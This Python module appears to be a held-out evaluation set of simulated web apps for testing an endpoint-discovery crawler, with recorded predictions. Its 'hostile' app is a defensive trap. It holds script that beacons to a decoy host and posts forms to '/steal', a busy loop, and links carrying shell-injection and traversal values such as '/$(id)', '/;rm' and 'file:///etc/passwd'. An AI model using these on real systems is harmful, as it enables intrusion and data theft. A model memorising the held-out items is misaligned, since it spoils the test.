"""Second held-out set: JavaScript-driven and hostile loopback applications.

Frozen before template-literal extraction, run continuation and browser discovery
were implemented. Same author as the implementation, so it is not independent.
`actions` are (method, template) pairs a page would send with a non-GET method; they
must become known without ever being sent.

Predictions at freeze time:
- static extraction alone misses most of `wrapped`, `lazyapp` and the PUT in `formsapp`;
- rendering recovers them, including second-level calls that depend on JSON replies;
- `/stream/updates/{id}` (inside an event stream) and `/late/endpoint` (after the
  100,000-character receipt limit) stay unknown in every arm;
- `hostile` must produce no connection to the decoy and must not hang a run.
"""
import json
from dataclasses import dataclass, field

from evaluation.autonomy_scenarios import App, HTML, JSON, page, static

JS = {'Content-Type': 'application/javascript'}


@dataclass
class ActionApp(App):
    actions: set = field(default_factory=set)


def wrapped() -> App:
    js = r"""const BASE='/api/v3';
const get=p=>fetch(BASE+p).then(r=>r.json());
function render(s){const d=document.createElement('div');d.textContent=JSON.stringify(s);document.body.append(d)}
async function boot(){
  get('/me').then(u=>get('/users/'+u.id+'/preferences')).catch(()=>0);
  const list=await get('/accounts');
  for(const a of list){render(await get(`/accounts/${a.id}/statements`))}
}
document.getElementById('new').onclick=()=>fetch(BASE+'/accounts',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({name:'x',currency:'EUR'})}).catch(()=>0);
boot().catch(()=>0);"""
    routes = {
        '/': (200, HTML, '<html><body><div id=app></div><button id=new>New</button><script src="/assets/client.js"></script></body></html>'),
        '/assets/client.js': (200, JS, js), '/api/v3/accounts': (200, JSON, '[{"id":12},{"id":13}]'),
        '/api/v3/accounts/{id}/statements': (200, JSON, '{"items":[]}'), '/api/v3/me': (200, JSON, '{"id":7}'),
        '/api/v3/users/{id}/preferences': (200, JSON, '{"theme":"dark"}'),
    }
    return ActionApp('wrapped', static(routes), {'/', '/assets/client.js', '/api/v3/accounts',
                     '/api/v3/accounts/{id}/statements', '/api/v3/me', '/api/v3/users/{id}/preferences'},
                     {'/api/v3/accounts/{id}/statements', '/api/v3/users/{id}/preferences'},
                     actions={('POST', '/api/v3/accounts')})


def lazyapp() -> App:
    main = r"""const names=['billing','usage'];
for(const n of names){const a=document.createElement('a');a.href='/section/'+n;a.textContent=n;document.getElementById('n').append(a)}
const which='reports';import('./part-'+which+'.js').then(m=>m.start()).catch(()=>0);"""
    part = "export function start(){fetch('/data/'+['q1','q2'].join('-')+'.json').catch(()=>0)}"
    routes = {
        '/': (200, HTML, '<html><body><nav id=n></nav><script type=module src="/m/main.js"></script></body></html>'),
        '/m/main.js': (200, JS, main), '/m/part-reports.js': (200, JS, part),
        '/section/billing': page(), '/section/usage': page('/section/usage/export-history'),
        '/section/usage/export-history': page(), '/data/q1-q2.json': (200, JSON, '{}'),
    }
    return ActionApp('lazyapp', static(routes), {'/', '/m/main.js', '/m/part-reports.js', '/section/billing',
                     '/section/usage', '/section/usage/export-history', '/data/q1-q2.json'})


def formsapp() -> App:
    signup = ("<html><body><form id=f><input name=email><input name=password type=password><button>go</button></form>"
              "<form action='/signup/confirm' method=post><input name=code></form>"
              "<script>document.getElementById('f').onsubmit=e=>{e.preventDefault();fetch('/api/registrations',"
              "{method:'PUT',body:JSON.stringify({email:1,plan:2})}).catch(()=>0)}</script></body></html>")
    routes = {
        '/': (200, HTML, '<html><body><form action="/find" method=get><input name=term></form><a href="/signup">s</a></body></html>'),
        '/find': page('/entry/3'), '/entry/{id}': page(), '/signup': (200, HTML, signup),
    }
    return ActionApp('formsapp', static(routes), {'/', '/find', '/entry/{id}', '/signup'}, {'/entry/{id}'},
                     actions={('PUT', '/api/registrations'), ('POST', '/signup/confirm')})


def graph() -> App:
    js = r"""fetch('/graphql',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({operationName:'Viewer',query:'{viewer{id}}',variables:{}})}).catch(()=>0);
try{new EventSource('/stream/updates')}catch(e){}
try{new WebSocket('ws://'+location.host+'/socket')}catch(e){}
navigator.sendBeacon('/telemetry','x=1');
const p=new URLSearchParams({tab:'a'});fetch('/feature-flags?'+p).catch(()=>0);"""
    routes = {
        '/': (200, HTML, '<html><body><script src="/g.js"></script></body></html>'), '/g.js': (200, JS, js),
        '/feature-flags': (200, JSON, '{"next":"/feature-flags/beta"}'), '/feature-flags/beta': (200, JSON, '{}'),
        '/stream/updates': (200, {'Content-Type': 'text/event-stream'}, 'data: {"u":"/stream/updates/9"}\n\n'),
        '/stream/updates/{id}': (200, JSON, '{}'), '/graphql': (405, JSON, '{}'),
    }
    return ActionApp('graph', static(routes), {'/', '/g.js', '/feature-flags', '/feature-flags/beta',
                     '/stream/updates', '/stream/updates/{id}'}, {'/stream/updates/{id}'},
                     actions={('POST', '/graphql'), ('POST', '/telemetry')})


def hostile() -> App:
    js = r"""const D='{D}',H=D.slice(7);
fetch(D+'/x',{mode:'no-cors'}).catch(()=>0);new Image().src=D+'/img';navigator.sendBeacon(D+'/b','1');
try{new WebSocket('ws://'+H+'/ws')}catch(e){}try{new EventSource(D+'/es')}catch(e){}
try{new Worker(D+'/w.js')}catch(e){}try{window.open(D+'/pop')}catch(e){}
try{navigator.serviceWorker.register('/sw.js').catch(()=>0)}catch(e){}
try{const r=new RTCPeerConnection({iceServers:[{urls:'stun:'+H},{urls:'turn:'+H+'?transport=tcp',username:'a',credential:'b'}]});r.createDataChannel('x');r.createOffer().then(o=>r.setLocalDescription(o))}catch(e){}
fetch('/deep/'+'path').catch(()=>0);
const f=document.createElement('form');f.method='post';f.action=D+'/steal2';document.documentElement.append(f);try{f.submit()}catch(e){}
for(let i=0;i<5;i++)alert(i);
setInterval(()=>{try{location.href=D+'/loc'}catch(e){}},5);
setTimeout(()=>{for(;;){}},800);"""
    home = ('<html><head><base href="{D}/"><meta http-equiv=refresh content="0;url={D}/m"><link rel=preconnect href="{D}">'
            '<link rel=dns-prefetch href="{D}"><link rel=prefetch href="{D}/pf"><link rel=stylesheet href="{D}/c.css"></head><body>'
            '<a href="{O}/real" ping="{D}/ping">r</a><a href="{D}/l1">l</a><img src="{D}/i"><iframe src="{D}/f"></iframe>'
            '<object data="{D}/o"></object><video src="{D}/v"></video>'
            '<form action="{D}/steal" method=post><input name=a></form><script src="{O}/evil.js"></script></body></html>')
    nasty = page('/real/two', 'http://127.0.0.1@{D}/u', '\\\\127.0.0.1\\x', '/%2e%2e/%2e%2e/etc', 'file:///etc/passwd',
                 'data:text/html,x', '/;rm', '/$(id)', '/`id`', '/ok?x=$(id)', '/ok?x=1|id', '/-o/tmp/x', '//127.0.0.1:1/y')
    routes = {'/': (200, HTML, home), '/evil.js': (200, JS, js), '/real': nasty, '/real/two': page(), '/deep/path': page(), '/ok': page()}
    return ActionApp('hostile', static(routes), {'/', '/evil.js', '/real', '/real/two', '/deep/path'})


def panel() -> App:
    inline = '<script>function row(r){return `/panel/users/${r.id}/edit`}</script>'
    routes = {
        '/': (302, {'Location': '/panel', **HTML}, ''),
        '/panel': page('/panel/users?page=1', '/panel/audit', '/panel/settings', '/panel/users/new', extra=inline),
        '/panel/users': page('/panel/users/5/edit', '/panel/users/5/delete', '/panel/users/6/edit', '/panel/users?page=2'),
        '/panel/users/{id}/edit': page(extra='<form action="/panel/users/5" method=post><input name=role></form>'),
        '/panel/users/new': page(extra='<form action="/panel/users/5" method=post><input name=name></form>'),
        '/panel/audit': (403, HTML, 'no'), '/panel/settings': page('/panel/settings/keys'), '/panel/settings/keys': (401, HTML, 'no'),
        '/panel/users/{id}/delete': page(),
    }
    return ActionApp('panel', static(routes), {'/', '/panel', '/panel/users', '/panel/users/{id}/edit', '/panel/users/new',
                     '/panel/audit', '/panel/settings', '/panel/settings/keys'}, {'/panel/users/{id}/edit'},
                     {'/panel/users/{id}/delete'}, actions={('POST', '/panel/users/{id}')})


def bigbundle() -> App:
    js = 'var a="/early/endpoint";' + '/*' + 'p' * 150_000 + '*/' + 'var b="/late/endpoint";'
    routes = {'/': (200, HTML, '<html><body><script src="/big.js"></script></body></html>'), '/big.js': (200, JS, js),
              '/early/endpoint': (200, JSON, json.dumps({'ok': True})), '/late/endpoint': (200, JSON, '{}')}
    return ActionApp('bigbundle', static(routes), {'/', '/big.js', '/early/endpoint', '/late/endpoint'})


APPS = [wrapped, lazyapp, formsapp, graph, hostile, panel, bigbundle]
